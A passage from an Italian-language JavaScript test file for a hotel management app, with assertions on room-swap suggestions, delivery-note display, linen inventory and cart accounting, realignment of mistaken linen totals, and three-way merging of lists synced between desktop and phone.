  // viaggia qui dentro uno scambio. Lunedi' 2-0 (Art 4, Art 5); Art 5 si scambia con
  // il soggiorno aperto di Art 14 o, identico, di Art 16.
  //                 mer gio ven sab dom lun mar
  var CELLE = { 'Art 4':  ['F', 'F', 'F', 'F', 'F', 'P', 'A'],
                'Art 5':  ['.', '.', 'A', 'F', 'F', 'P', '.'],
                'Art 14': ['.', '.', '.', 'A', 'F', 'F', 'F'],
                'Art 16': ['.', '.', '.', 'A', 'F', 'F', 'F'] };
  var CHIAVE = { F: 'fermate', P: 'partenze', C: 'cambi', A: 'arrivi' };
  Object.keys(CELLE).forEach(function (r) {
    CELLE[r].forEach(function (c, i) { if (CHIAVE[c]) G[i].soulart[CHIAVE[c]].push(r); });
  });
  var tipi = {};
  Object.keys(CELLE).forEach(function (r) { tipi[r] = 'AS DLX DP'; });
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: tipi };

  var s = hkSuggestMoves(30, null);
  var sposta = s.mosse.filter(function (m) { return m.tipo === 'scambia' && m.from === 'Art 5' && m.yStart === 3; });
  ok('c\'e\' una proposta col soggiorno di sabato', sposta.length > 0, true);
  ok('il soggiorno e\' segnato come aperto oltre il Piano', !!(sposta[0] && sposta[0].yOpen), true);
  // Art 14 e Art 16 hanno lo stesso soggiorno e stanno dalla stessa parte: scambiare con
  // l'una o con l'altra e' la stessa cosa. Una proposta sola.
  ok('soggiorni identici: una proposta sola', sposta.length, 1);

  var riga = renderHkSuggestions(null).replace(/<[^>]*>/g, ' ').replace(/\s+/g, ' ');
  ok('non scrive una partenza che il Piano non conosce', /Sab 31\/10 → Mar 3\/11/.test(riga), false);
  ok('dice che il soggiorno continua',                  /Sab 31\/10 in poi/.test(riga), true);
  ok('e avvisa di controllare le notti dopo nel PMS',   /le notti dopo vanno controllate nel PMS/.test(riga), true);

  pianoData = _piano;
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Bilanciamento camere: mai uno scambio fra prenotazioni identiche');
// 28/10/2026. "Scambia Art 12 con Art 14" quando le due prenotazioni hanno le stesse date
// non cambia niente per nessuno. Il caso visto in Compass era un altro: una partiva l'ultimo
// giorno del Piano, l'altra continuava oltre, ed entrambe erano scritte "Dom 1/11 → Mar 3/11".
(function () {
  var _piano = pianoData;
  function piano(CELLE) {
    var NOMI = ['Mer 28/10', 'Gio 29/10', 'Ven 30/10', 'Sab 31/10', 'Dom 1/11', 'Lun 2/11', 'Mar 3/11'];
    var G = NOMI.map(function (n, i) {
      var d = new Date(2027, 9, 28 + i, 12);
      return { label: n, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/2027',
               soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
               liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
    });
    var CHIAVE = { F: 'fermate', P: 'partenze', C: 'cambi', A: 'arrivi' }, tipi = {};
    Object.keys(CELLE).forEach(function (r) {
      tipi[r] = 'AS DLX DP';
      CELLE[r].forEach(function (c, i) { if (CHIAVE[c]) G[i].soulart[CHIAVE[c]].push(r); });
    });
    pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: tipi };
  }
  function fra12e14() {
    return hkSuggestMoves(30, null).mosse.filter(function (m) {
      return (m.from === 'Art 12' && m.to === 'Art 14') || (m.from === 'Art 14' && m.to === 'Art 12');
    });
  }
  // Matarese (Art 4, 5, 12) ha piu' partenze: uno scambio converrebbe, se cambiasse qualcosa.
  piano({ 'Art 12': ['.', 'A', 'F', 'P', 'A', 'F', 'F'],
          'Art 14': ['.', 'A', 'F', 'P', 'A', 'F', 'F'],
          'Art 4':  ['F', 'F', 'F', 'P', '.', 'A', 'F'],
          'Art 5':  ['F', 'F', 'F', 'P', 'A', 'F', 'P'] });
  ok('prenotazioni con le stesse date: nessuno scambio fra le due camere', fra12e14().length, 0);

  // Stesso arrivo, ma Art 12 parte martedi' (ultimo giorno del Piano) e Art 14 continua.
  piano({ 'Art 12': ['.', '.', '.', '.', 'A', 'F', 'P'],
          'Art 14': ['.', '.', '.', '.', 'A', 'F', 'F'],
          'Art 4':  ['F', 'F', 'F', 'F', 'F', 'F', 'P'],
          'Art 5':  ['F', 'F', 'F', 'F', 'F', 'F', 'P'] });
  var riga = renderHkSuggestions(null).replace(/<[^>]*>/g, ' ').replace(/\s+/g, ' ');
  ok('le due prenotazioni non sono piu\' scritte uguali', /Art 14 → Art 12 Dom 1\/11 → Mar 3\/11/.test(riga), false);
  ok('quella che continua dice "in poi"',                  /Art 14 → Art 12 Dom 1\/11 in poi/.test(riga), true);

  // L'esempio del QM: Art 12 e Art 14 arrivano lunedi' 2/11 e partono martedi' 3/11. La
  // proposta era "1) Art 14 → Art 16, 2) Art 12 → Art 14": un giro lungo per "Art 12 → Art 16".
  piano({ 'Art 12': ['.', '.', '.', '.', '.', 'A', 'P'],
          'Art 14': ['.', '.', '.', '.', '.', 'A', 'P'],
          'Art 16': ['.', '.', '.', '.', '.', '.', '.'],
          'Art 4':  ['.', '.', '.', '.', '.', '.', 'P'],
          'Art 5':  ['.', '.', '.', '.', '.', '.', 'P'] });
  var tutte = hkSuggestMoves(30, null).mosse;
  ok('niente catena che passa per una prenotazione gemella', tutte.filter(function (m) { return m.tipo === 'catena' || m.tipo === 'catena-multi'; }).length, 0);
  ok('resta lo spostamento diretto Art 12 → Art 16',        tutte.some(function (m) { return m.tipo === 'sposta' && m.from === 'Art 12' && m.to === 'Art 16'; }), true);

  // Scambio in blocco: le gemelle restano dove sono, si muove solo il resto.
  piano({ 'Art 12': ['.', '.', '.', '.', '.', 'A', 'P'],
          'Art 14': ['.', 'A', 'P', 'A', 'P', 'A', 'P'],
          'Art 16': ['F', 'F', 'P', 'F', 'P', '.', '.'],
          'Art 18': ['F', 'F', 'P', 'F', 'P', '.', '.'] });
  var blocchi = hkSuggestMoves(30, null).mosse.filter(function (m) { return m.tipo === 'scambio-blocco' && m.from === 'Art 12' && m.to === 'Art 14'; });
  ok('il blocco fra Art 12 e Art 14 c\'e\'',        blocchi.length, 1);
  var bl = blocchi[0] || {};
  ok('Art 12 non cede la prenotazione gemella',     JSON.stringify((bl.perA || []).map(function (p) { return p.start; })), '[]');
  ok('Art 14 cede solo le altre due',               JSON.stringify((bl.perB || []).map(function (p) { return p.start; })), '[1,3]');
  var rb = renderHkSuggestions(null).replace(/<[^>]*>/g, ' ').replace(/\s+/g, ' ');
  ok('nessun passo con la prenotazione gemella',    /Art 1[24] → Art 1[24] Lun 2\/11 → Mar 3\/11/.test(rb), false);
  ok('lo dice in chiaro',                           /Le prenotazioni con le stesse date nelle due camere restano dove sono/.test(rb), true);

  pianoData = _piano;
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('DDT: la descrizione si legge per intero nella maschera');
// 28/10/2026. In "Modifica DDT" la descrizione stava in una casella da 130px: "White, igiene
// intima" e basta. Ora e' una casella che va a capo, su una riga sua, e passa da _esc.
(function () {
  var _d = _ddtParsedData, box = document.getElementById('ddt-parsed-result');
  var lunga = 'Window, set igiene orale in bustina termosaldata, confezione da 250 pz "Tipo A"';
  var html = '';
  var finto = { style: {}, set innerHTML(v) { html = v; }, get innerHTML() { return html; } };
  var _get = document.getElementById;
  document.getElementById = function (id) { return id === 'ddt-parsed-result' ? finto : _get.call(document, id); };
  try {
    _ddtParsedData = { data: '01/01/2027', numero_ddt: 'PROVA-1', totale_ordine: 10,
                       articoli: [{ descrizione: lunga, qta: 1200, unita: 'PZ', prezzo_unit: 0.08, totale: 96 }] };
    ddtShowParsedResult(_ddtParsedData);
  } finally { document.getElementById = _get; _ddtParsedData = _d; }
  var m = html.match(/<textarea[^>]*>([^<]*)<\/textarea>/);
  ok('la descrizione e\' in una casella che va a capo', !!m, true);
  ok('c\'e\' tutta, virgolette comprese',              m && m[1].replace(/&quot;/g, '"'), lunga);
  ok('ha abbastanza righe per leggerla',               /<textarea rows="2"/.test(html), true);
  ok('nessuna colonna stretta da 130px',               /130px/.test(html), false);
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Bilanciamento camere: oggi non si propone, si parte da domani');
// Nessuna mossa puo' cambiare oggi (si spostano solo soggiorni che arrivano DOPO oggi),
// eppure il pannello apriva proprio oggi, col suo "5 · 2" rosso e niente da fare.
// Qui il Piano contiene davvero la data di oggi (indice 2), costruita a runtime.
(function () {
  var _piano = pianoData, _nav = pianoNavIdx;
  var base = new Date(); base.setHours(12, 0, 0, 0); base.setDate(base.getDate() - 2);
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(base); d.setDate(base.getDate() + i);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  var CELLE = { 'Art 12': ['F', 'P', '.', '.', '.', 'A', 'F'],
                'Art 14': ['F', 'F', 'C', 'C', 'P', 'A', 'F'],
                'Art 16': ['F', 'F', 'C', 'C', 'F', 'F', 'F'] };
  var CHIAVE = { F: 'fermate', P: 'partenze', C: 'cambi', A: 'arrivi' };
  Object.keys(CELLE).forEach(function (r) {
    CELLE[r].forEach(function (c, i) { if (CHIAVE[c]) G[i].soulart[CHIAVE[c]].push(r); });
  });
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [],
                tipi: { 'Art 12': 'AS DLX DP', 'Art 14': 'AS DLX DP', 'Art 16': 'AS SUP' } };
  pianoNavIdx = 2;
  ok('oggi e\' nel Piano (indice 2)',        pianoGetGiornoIdx(), 2);
  ok('le proposte partono da domani',       _hkPrimoGiorno(), 3);
  ok('oggi non conta fra gli sbilanciati',  hkSuggestMoves(30, null).sbilanciati.every(function (g) { return g.i > 2; }), true);
  ok('oggi non ha mosse da proporre',       hkSuggestMoves(1, 2).totMosse || 0, 0);

  var html = renderHkSuggestions(2);
  var chips = [], re = /<button onclick="hkGiorno\((\d+)\)"[^>]*background:([^;]*);/g, m;
  while ((m = re.exec(html))) chips.push({ i: +m[1], att: m[2] === 'var(--accent)' });
  ok('niente pulsanti per oggi e per i giorni passati', chips.every(function (c) { return c.i > 2; }), true);
  ok('restano domani e i giorni dopo',                  chips.length, 4);
  ok('col giorno di oggi selezionato si apre domani',   chips.filter(function (c) { return c.att; }).map(function (c) { return c.i; }).join(), '3');
  ok('il titolo parla di domani',                       /Come bilanciare G3/.test(html), true);

  pianoData = _piano; pianoNavIdx = _nav;
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Giacenza biancheria: il magazzino si ancora al conteggio, il carico no');
// Il magazzino NON e' un numero che si digita: riparte sempre dall'ultimo conteggio
// fisico registrato e applica i movimenti successivi (stesso schema del fondo cassa).
// Cio' che ha in mano una cameriera e' invece indipendente dal conteggio dello scaffale:
// contare il magazzino dice quanti pezzi ci sono LI', non quanti ne ha ancora lei sul
// carrello. Confondere le due cose azzererebbe i carichi aperti a ogni inventario.
(function () {
  var _g = _giac, _h = _giacHotel;
  var t = 1000;
  function mov(o) { o.id = 'm' + (++t); o.ts = t; o.hotel = o.hotel || 'sa'; return o; }
  _giacHotel = 'sa';
  _giac = { movimenti: [
    mov({ data: '01/09/2026', tipo: 'conteggio',    q: { Federa: 100, 'Telo doccia': 40 } }),
    mov({ data: '02/09/2026', tipo: 'prelievo',     persona: 'Rossi A.',  q: { Federa: 12, 'Telo doccia': 6 } }),
    mov({ data: '02/09/2026', tipo: 'prelievo',     persona: 'Bianchi G.', q: { Federa: 8 } }),
    mov({ data: '03/09/2026', tipo: 'restituzione', persona: 'Rossi A.',  q: { Federa: 4 } })
  ], tipologie: null };

  var mag = _giacMagazzino('sa');
  ok('il conteggio fa da base',            mag.contato, true);
  ok('e dice di quando e\'',               mag.data, '01/09/2026');
  ok('federe: 100 -12 -8 +4',              mag.q.Federa, 84);
  ok('teli doccia: 40 -6',                 mag.q['Telo doccia'], 34);

  var car = _giacCarico('sa');
  ok('Rossi ha in mano 12-4 federe',       car['Rossi A.'].q.Federa, 8);
  ok('piu\' i 6 teli: 14 pezzi',           car['Rossi A.'].tot, 14);
  ok('Bianchi ne ha 8',                    car['Bianchi G.'].tot, 8);
  ok('in mano in tutto',                   _giacTot(_giacCaricoTot('sa')), 22);
  // La giacenza totale e' magazzino + quello che gira: nessun pezzo sparisce solo perche'
  // e' su un carrello.
  ok('giacenza totale = 140 di partenza',  _giacTot(mag.q) + _giacTot(_giacCaricoTot('sa')), 140);

  // `apertoDa` NON e' la data dell'ultimo prelievo: e' il giorno in cui il carico si e'
  // aperto e non e' piu' tornato a zero. E' l'unica cosa azionabile ("in sospeso da N
  // giorni"); l'ultimo prelievo direbbe il contrario proprio quando serve di piu'.
  ok('Rossi ha un carico aperto dal 02',   car['Rossi A.'].apertoDa, '02/09/2026');
  ok('ma l\'ultimo movimento e\' del 03',  car['Rossi A.'].ultimo,   '03/09/2026');

  // Un secondo conteggio riparte da zero sul magazzino ma NON tocca i carichi aperti.
  _giac.movimenti.push(mov({ data: '04/09/2026', tipo: 'conteggio', q: { Federa: 80, 'Telo doccia': 34 } }));
  var mag2 = _giacMagazzino('sa');
  ok('il nuovo conteggio diventa la base',  mag2.q.Federa, 80);
  ok('e i carichi restano dov\'erano',      _giacCarico('sa')['Rossi A.'].tot, 14);

  // Chi restituisce tutto chiude il carico: apertoDa torna vuoto, e non deve restare
  // acceso l'avviso "in sospeso da N giorni" su una che non ha piu' niente in mano.
  _giac.movimenti.push(mov({ data: '05/09/2026', tipo: 'restituzione', persona: 'Rossi A.', q: { Federa: 8, 'Telo doccia': 6 } }));
  var car3 = _giacCarico('sa');
  ok('Rossi ha riportato tutto',            car3['Rossi A.'].tot, 0);
  ok('e il carico non e\' piu\' aperto',    String(car3['Rossi A.'].apertoDa), 'null');
  ok('il magazzino se li riprende',         _giacMagazzino('sa').q.Federa, 88);

  // AGGIUNTA — pezzi nuovi che entrano in magazzino e non erano di nessuno (un acquisto,
  // una consegna del fornitore). Fa +1 sul magazzino come una restituzione, ma NON deve
  // chiudere il carico di nessuno: prima che esistesse, per registrare merce nuova si era
  // costretti a intestare una restituzione a qualcuno, e quel qualcuno si ritrovava un
  // carico negativo — cioe' un ammanco inventato.
  var _carPrima = _giacTot(_giacCaricoTot('sa'));
  _giac.movimenti.push(mov({ data: '06/09/2026', tipo: 'aggiunta', q: { Federa: 20, Scendibagno: 5 } }));
  ok('l\'aggiunta entra in magazzino',      _giacMagazzino('sa').q.Federa, 108);
  ok('anche su una voce mai contata',       _giacMagazzino('sa').q.Scendibagno, 5);
  ok('e non tocca nessun carico',           _giacTot(_giacCaricoTot('sa')), _carPrima);
  ok('non inventa una persona',             Object.keys(_giacCarico('sa')).indexOf('') , -1);

  // Il carico si decide su `carico`, NON sul segno: aggiunta e restituzione hanno lo
  // stesso +1. Se un domani il controllo tornasse sul segno, una persona finita per
  // sbaglio su un'aggiunta si vedrebbe accreditare pezzi che non ha mai preso.
  _giac.movimenti.push(mov({ data: '06/09/2026', tipo: 'aggiunta', persona: 'Bianchi G.', q: { Federa: 7 } }));
  ok('una persona su un\'aggiunta e ignorata', _giacCarico('sa')['Bianchi G.'].tot, 8);
  ok('ma il magazzino la conta lo stesso',      _giacMagazzino('sa').q.Federa, 115);

  ok('l\'aggiunta somma al magazzino',      (GIAC_TIPI.aggiunta || {}).segno, 1);
  ok('e non e\' un movimento di carico',    (GIAC_TIPI.aggiunta || {}).carico, false);
  ok('quindi non chiede un nome',           String((GIAC_TIPI.aggiunta || {}).persona), 'null');
  ok('la restituzione un nome lo chiede',   !!GIAC_TIPI.restituzione.persona, true);
  // L'ordine delle chiavi e' l'ordine dei pulsanti nella maschera: Aggiunta sta fra
  // Restituzione e Conteggio, come chiesto dal QM.
  ok('sta fra restituzione e conteggio',    Object.keys(GIAC_TIPI).join(','), 'prelievo,restituzione,aggiunta,conteggio');

  // Le strutture non si mescolano. Dal 07/09/2026 il magazzino e' uno solo (SoulArt) e
  // nessuno scrive piu' movimenti col Boutique, ma il filtro per struttura deve reggere
  // lo stesso: i movimenti gia' salvati con hotel:'bh' non vanno scartati ne' sommati al
  // SoulArt, e se un domani il Boutique aprisse un suo magazzino il filtro e' gia' quello.
  _giac.movimenti.push(mov({ data: '05/09/2026', tipo: 'prelievo', hotel: 'bh', persona: 'Verdi M.', q: { Federa: 30 } }));
  ok('il Boutique non tocca il SoulArt',    _giacMagazzino('sa').q.Federa, 115);
  ok('e il carico e\' solo suo',            Object.keys(_giacCarico('bh')).join(','), 'Verdi M.');
  ok('SoulArt non vede Verdi',              _giacCarico('sa')['Verdi M.'] === undefined, true);

  // Senza nessun conteggio il magazzino NON va mostrato: sarebbe "restituito meno
  // prelevato", cioe' quasi sempre un negativo che sembra un guasto. La vista lo
  // dichiara "da contare", e per farlo deve poterlo sapere.
  _giac = { movimenti: [mov({ data: '01/09/2026', tipo: 'prelievo', persona: 'Rossi A.', q: { Federa: 5 } })], tipologie: null };
  ok('mai contato lo dice',                 _giacMagazzino('sa').contato, false);
  ok('ma il carico si conta lo stesso',     _giacCarico('sa')['Rossi A.'].tot, 5);

  // Una tipologia tolta dall'elenco non porta via i pezzi che ha ancora in giro: esce
  // dalla maschera, ma resta in fondo alla tabella. Altrimenti si perderebbero dei numeri
  // cambiando una riga di configurazione.
  _giac = { movimenti: [
    mov({ data: '01/09/2026', tipo: 'conteggio', q: { Federa: 10, Accappatoio: 7 } })
  ], tipologie: ['Federa'] };
  ok('l\'elenco corrente e\' una voce',     _giacVoci().length, 1);
  ok('ma la voce con pezzi resta visibile', _giacVociUsate('sa').join(','), 'Federa,Accappatoio');
  ok('e il totale la comprende',            _giacTot(_giacMagazzino('sa').q), 17);

  // Le due liste di partenza sono quelle dei fogli camera, non quelle dei resi: giacenza,
  // consumi e giro devono parlare degli stessi pezzi.
  ok('le voci di partenza sono BIA_VOCI',   GIAC_VOCI_DEFAULT.join('|'), BIA_VOCI.join('|'));
  // La giacenza ha UNA struttura sola, e non e' piu' un alias di BIA_HOTELS: il magazzino
  // esiste solo al SoulArt. Il nome pero' deve restare quello del giro, altrimenti la
  // stessa struttura si chiamerebbe in due modi in due pannelli.
  ok('la giacenza ha una struttura sola',   Object.keys(GIAC_HOTELS).join(','), 'sa');
  ok('e si chiama come nel giro',           GIAC_HOTELS.sa, BIA_HOTELS.sa);
  ok('il Boutique non e\' una struttura',   GIAC_HOTELS.bh === undefined, true);

  // Un nome con l'apostrofo passa da due interpretazioni (HTML e poi JS) prima di
  // arrivare nell'onclick: senza neutralizzarlo, D'Angelo romperebbe il pulsante — e
  // nell'organico ci sono gia' dei D'.
  ok('l\'apostrofo non rompe l\'onclick',   _giacJs("D'Angelo"), "D\\'Angelo");
  ok('e nemmeno un < in una nota',          _giacEsc('<b>'), '&lt;b&gt;');

  // L'eliminazione deve segnare l'id fra i rimossi PRIMA del salvataggio, altrimenti la
  // fusione col cloud lo rimette dentro e il cestino non cancella niente (il difetto che
  // resiDelRow si era dimenticato).
  ok('giacEliminaMovimento segna il rimosso', /_qmSegnaRimosso/.test(String(giacEliminaMovimento)), true);

  _giac = _g; _giacHotel = _h;
})();

sez('Biancheria: un totale congelato sbagliato si può riallineare');
// Caso reale del 19/09/2026 (Boutique): la consegna del 17 era stata registrata con 123
// asciugamani bidet invece di 24, i consumi del 15 e del 16 sono stati rifatti a mano, e
// il 123 restava il "doveva portare" del 19 — inventando un ammanco di un centinaio di
// pezzi. Dalla maschera non si poteva correggere: selezionando la data del giro gia'
// registrato, la casella mostra il valore CONGELATO e non quello ricalcolato, quindi
// "Aggiorna giro" risalvava lo stesso numero sbagliato.
(function () {
  var _prima = _bia, _prevHotel = _biaHotel;
  function cons(data, bidet) { return { id: 'c' + data, hotel: 'bh', data: data, q: { 'Asciugamano bidet': bidet } }; }
  function scena(extra) {
    // Il consumo del 17 e' quello del giorno del giro: Raimondo passa alle 8, quindi esce
    // con la consegna DOPO e non deve entrare in questo periodo.
    _bia = { consumi: [cons('15/09/2026', 14), cons('16/09/2026', 10), cons('17/09/2026', 99)],
             giri: [ { id: 'g0', hotel: 'bh', data: '15/09/2026', consegnato: { 'Asciugamano bidet': 20 }, ricevuto: { 'Asciugamano bidet': 20 } },
                     Object.assign({ id: 'g1', hotel: 'bh', data: '17/09/2026',
                                     consegnato: { 'Asciugamano bidet': 123 },
                                     ricevuto: { 'Asciugamano bidet': 20 } }, extra || {}) ] };
    _biaHotel = 'bh';
    return _bia.giri[1];
  }

  // Il periodo della consegna del 17 e' il 15 e il 16: 14+10 = 24, non 123.
  var g = scena();
  ok('il periodo della consegna e\' quello giusto', _biaTot(_biaSommaDelGiro(g)), 24);

  var sc = _biaScostamento(g);
  ok('lo scostamento viene visto',            !!sc, true);
  // Guardie su `sc`: senza, una regressione che lo azzera farebbe esplodere il file di
  // controlli invece di stampare le righe che non tornano.
  ok('nomina la voce che non torna',          sc && sc.voci.length && sc.voci[0].voce, 'Asciugamano bidet');
  ok('dice il valore congelato',              sc && sc.voci[0].congelato, 123);
  ok('e quello che dicono i consumi',         sc && sc.voci[0].consumi, 24);
  // Senza `daiConsumi` non si puo' sapere se il 123 fosse un refuso o un sacco davvero
  // diverso: l'avviso lo dice, non lo afferma.
  ok('non sa da dove venisse il numero',      sc && sc.noto, false);

  // Il "doveva portare" della consegna successiva e' proprio quel totale congelato: e' li'
  // che il numero sbagliato si vede, mentre la causa sta nel giro prima.
  ok('il 19 si aspetta il numero sbagliato',  _biaAtteso('bh', '19/09/2026')['Asciugamano bidet'], 123);

  // Riallineare: il totale congelato torna quello dei consumi, e con esso il "doveva
  // portare" del giro dopo.
  _biaApplicaRiallineo(g, sc);
  ok('riallineato, il congelato e\' 24',      g.consegnato['Asciugamano bidet'], 24);
  ok('e il 19 si aspetta 24',                 _biaAtteso('bh', '19/09/2026')['Asciugamano bidet'], 24);
  ok('e l\'avviso si spegne',                 _biaScostamento(g), null);
  ok('la correzione lascia traccia',          g.edits && g.edits.length, 1);
  ok('e dice da che valore veniva',           g.edits[0].vecchio['Asciugamano bidet'], 123);

  // Un totale scritto a mano di proposito NON e' un disallineamento: alla registrazione i
  // consumi dicevano 24 e chi contava il sacco ha messo 30 lo stesso. Segnalarlo per
  // sempre sarebbe un avviso che si impara a ignorare.
  var m = scena({ consegnato: { 'Asciugamano bidet': 30 }, daiConsumi: { 'Asciugamano bidet': 24 } });
  ok('il totale scritto a mano non si segnala', _biaScostamento(m), null);

  // Registrato col valore calcolato e consumi corretti DOPO: qui si sa cosa e' successo.
  var d = scena({ daiConsumi: { 'Asciugamano bidet': 123 } });
  var scD = _biaScostamento(d);
  ok('consumi corretti dopo: segnalato',      !!scD, true);
  ok('e qui si sa da dove veniva il numero',  scD && scD.noto, true);

  // "Va bene cosi'": si registra che e' stato verificato contro QUESTI consumi, e l'avviso
  // si spegne senza toccare il totale congelato.
  _biaApplicaConferma(d, scD);
  ok('confermato, l\'avviso si spegne',       _biaScostamento(d), null);
  ok('e il totale congelato non e\' cambiato', d.consegnato['Asciugamano bidet'], 123);

  // Un giro allineato non deve mai comparire come da correggere.
  var pari = scena({ consegnato: { 'Asciugamano bidet': 24 } });
  ok('un giro allineato non si segnala',      _biaScostamento(pari), null);

  // La registrazione salva la somma calcolata accanto al totale congelato: senza, la
  // distinzione fra refuso e scelta non si potrebbe piu' fare per i giri futuri.
  ok('biaRegistraGiro salva daiConsumi',      /daiConsumi:daiConsumi|g\.daiConsumi=daiConsumi/.test(String(biaRegistraGiro)), true);
  // Chiede sempre conferma: un giro gia' chiuso puo' essere stato firmato da Raimondo.
  ok('il riallineo chiede conferma',          /cqConferma/.test(String(biaRiallineaGiro)), true);
  ok('e passa dalla funzione verificata',     /_biaApplicaRiallineo/.test(String(biaRiallineaGiro)), true);

  _bia = _prima; _biaHotel = _prevHotel;
})();

sez('Elenchi condivisi col telefono: la fusione a tre non perde niente');
// Scenario del difetto (23/09/2026): Compass aperto dalla mattina con la copia delle 8, il
// telefono aggiunge un DDT alle 10, Compass ne corregge un altro alle 15. Prima vinceva la
// copia di Compass e il DDT del telefono spariva.
(function () {
  var ids = function (a) { return a.map(function (x) { return x.id; }).sort().join(','); };
  var base = [{ id: 'a', t: 1 }, { id: 'b', t: 1 }];
  var cloud = [{ id: 'a', t: 1 }, { id: 'b', t: 1 }, { id: 'tel', t: 1 }];      // aggiunto dal telefono
  var loc = [{ id: 'a', t: 2 }, { id: 'b', t: 1 }];                            // corretto su Compass
  var f = _qmTre(base, loc, cloud);
  ok('il DDT del telefono resta',                   ids(f), 'a,b,tel');
  ok('e la correzione di Compass pure',             f.filter(function (x) { return x.id === 'a'; })[0].t, 2);
  // Cancellato qui: sparisce anche se il cloud lo ha ancora.
  ok('cancellato qui: si toglie',                   ids(_qmTre(base, [{ id: 'a', t: 1 }], cloud)), 'a,tel');
  // Cancellato altrove: non torna dentro da questa copia vecchia.
  ok('cancellato altrove: non ritorna',             ids(_qmTre(base, base, [{ id: 'a', t: 1 }])), 'a');
  // ...salvo che qui sia stato modificato nel frattempo: la modifica non si butta.
  ok('cancellato altrove ma corretto qui: resta',   ids(_qmTre(base, [{ id: 'a', t: 1 }, { id: 'b', t: 9 }], [{ id: 'a', t: 1 }])), 'a,b');
  // Modificato solo altrove: vince l'altra postazione, non la copia vecchia di questa.
  ok('modificato solo altrove: vince il cloud',     _qmTre(base, base, [{ id: 'a', t: 5 }, { id: 'b', t: 1 }])[0].t, 5);
  // Senza base (prima volta dopo l'aggiornamento): si uniscono, niente sparisce.
  ok('senza base: si uniscono le due copie',        ids(_qmTre(null, [{ id: 'x' }], [{ id: 'y' }])), 'x,y');
  // Oggetti (catalogo per codice a barre, spunte delle recensioni).
  var cb = { p1: { n: 'Sapone' } };
  var fo = _qmTre(cb, { p1: { n: 'Sapone' }, p2: { n: 'Nuovo da Compass' } }, { p1: { n: 'Sapone' }, p3: { n: 'Nuovo dal telefono' } });
  ok('catalogo: i due prodotti nuovi ci sono',      Object.keys(fo).sort().join(','), 'p1,p2,p3');
  ok('catalogo: prodotto cancellato qui sparisce',  Object.keys(_qmTre(cb, {}, cb)).length, 0);
  ok('spunte recensioni: due Mac, due spunte',      Object.keys(_qmTre({}, { r1: true }, { r2: true })).sort().join(','), 'r1,r2');
  ok('spunta tolta qui: non torna',                 Object.keys(_qmTre({ r1: true }, {}, { r1: true })).length, 0);
  // Righe senza id (vecchi record): si confrontano per contenuto, non si perdono.
  ok('righe senza id: restano',                     _qmTre(null, [{ n: 1 }], [{ n: 1 }, { n: 2 }]).length, 2);

  // Cloud illeggibile: non si scrive alla cieca. Cloud vuoto: si tiene il locale.
  localStorage.setItem('qm_prova_elenco', JSON.stringify([{ id: 'l' }]));
  var r = _qmElencoAssorbi('qm_prova_elenco', null, []);
  ok('cloud vuoto: il locale non si svuota',        ids(r.fuso), 'l');
  var visto = null;
  _qmElencoAssorbi('qm_prova_elenco', [{ id: 'c' }], [], function (f) { visto = ids(f); });
  ok('chi tiene l\'elenco in memoria viene avvisato', visto, 'c,l');
  ok('e la base diventa la copia del cloud',        ids(_qmBaseLeggi('qm_prova_elenco')), 'c');
  localStorage.removeItem('qm_prova_elenco'); localStorage.removeItem('qmbase:qm_prova_elenco');

  // Memoria del browser piena (30/12/2026: 12 DDT di novembre tolti dal cloud).
  (function () {
    var K = 'qm_prova_piena', vero = localStorage.setItem, r1 = [{ id: 'a' }], r3 = [{ id: 'a' }, { id: 'n1' }, { id: 'n2' }];
    localStorage.setItem(K, JSON.stringify(r1)); localStorage.setItem('qmbase:' + K, JSON.stringify(r1));
    var esito, dopo2, disco, base, ricarica;
    localStorage.setItem = function (k, v) { if (k === K) throw new Error('QuotaExceeded'); return vero.call(localStorage, k, v); };
    try {
      _qmElencoAssorbi(K, r3, []);                         // arrivano due record, qui non entrano
      disco = localStorage.getItem(K); base = localStorage.getItem('qmbase:' + K);
      dopo2 = _qmElencoAssorbi(K, r3, []);                 // il giro dopo
      esito = _qmLocale(K, []);
      delete _qmMem[K];                                    // pagina ricaricata: resta solo il disco
      ricarica = _qmElencoAssorbi(K, r3, []);
    } finally { localStorage.setItem = vero; }
    ok('memoria piena: al giro dopo i record nuovi restano nel cloud', ids(dopo2.fuso) + ' ' + dopo2.diverso, 'a,n1,n2 false');
    ok('memoria piena: base e copia su disco restano la coppia di prima', disco === base, true);
    ok('memoria piena: l\'elenco aggiornato si vede lo stesso', ids(esito), 'a,n1,n2');
    ok('memoria piena e pagina ricaricata: niente si toglie dal cloud', ids(ricarica.fuso), 'a,n1,n2');
    delete _qmMem[K]; localStorage.removeItem(K);
    localStorage.setItem('qmbase:' + K, JSON.stringify(r3));
    ok('copia locale assente con la base presente: non vale come cancellazione', ids(_qmElencoAssorbi(K, r3, []).fuso), 'a,n1,n2');
    localStorage.removeItem(K); localStorage.removeItem('qmbase:' + K);
    var D = 'qm_ddt', p1 = localStorage.getItem(D), p2 = localStorage.getItem('qmbase:' + D), c5 = ['a', 'b', 'c', 'd', 'e'].map(function (x) { return { id: x }; });
    localStorage.setItem('qmbase:' + D, JSON.stringify(c5));
    ok('DDT: più di 3 spariti insieme sono un guasto, restano', (localStorage.setItem(D, JSON.stringify([c5[0]])), ids(_qmElencoAssorbi(D, c5, []).fuso)), 'a,b,c,d,e');
    localStorage.setItem(D, JSON.stringify(c5.slice(1))); localStorage.setItem('qmbase:' + D, JSON.stringify(c5));
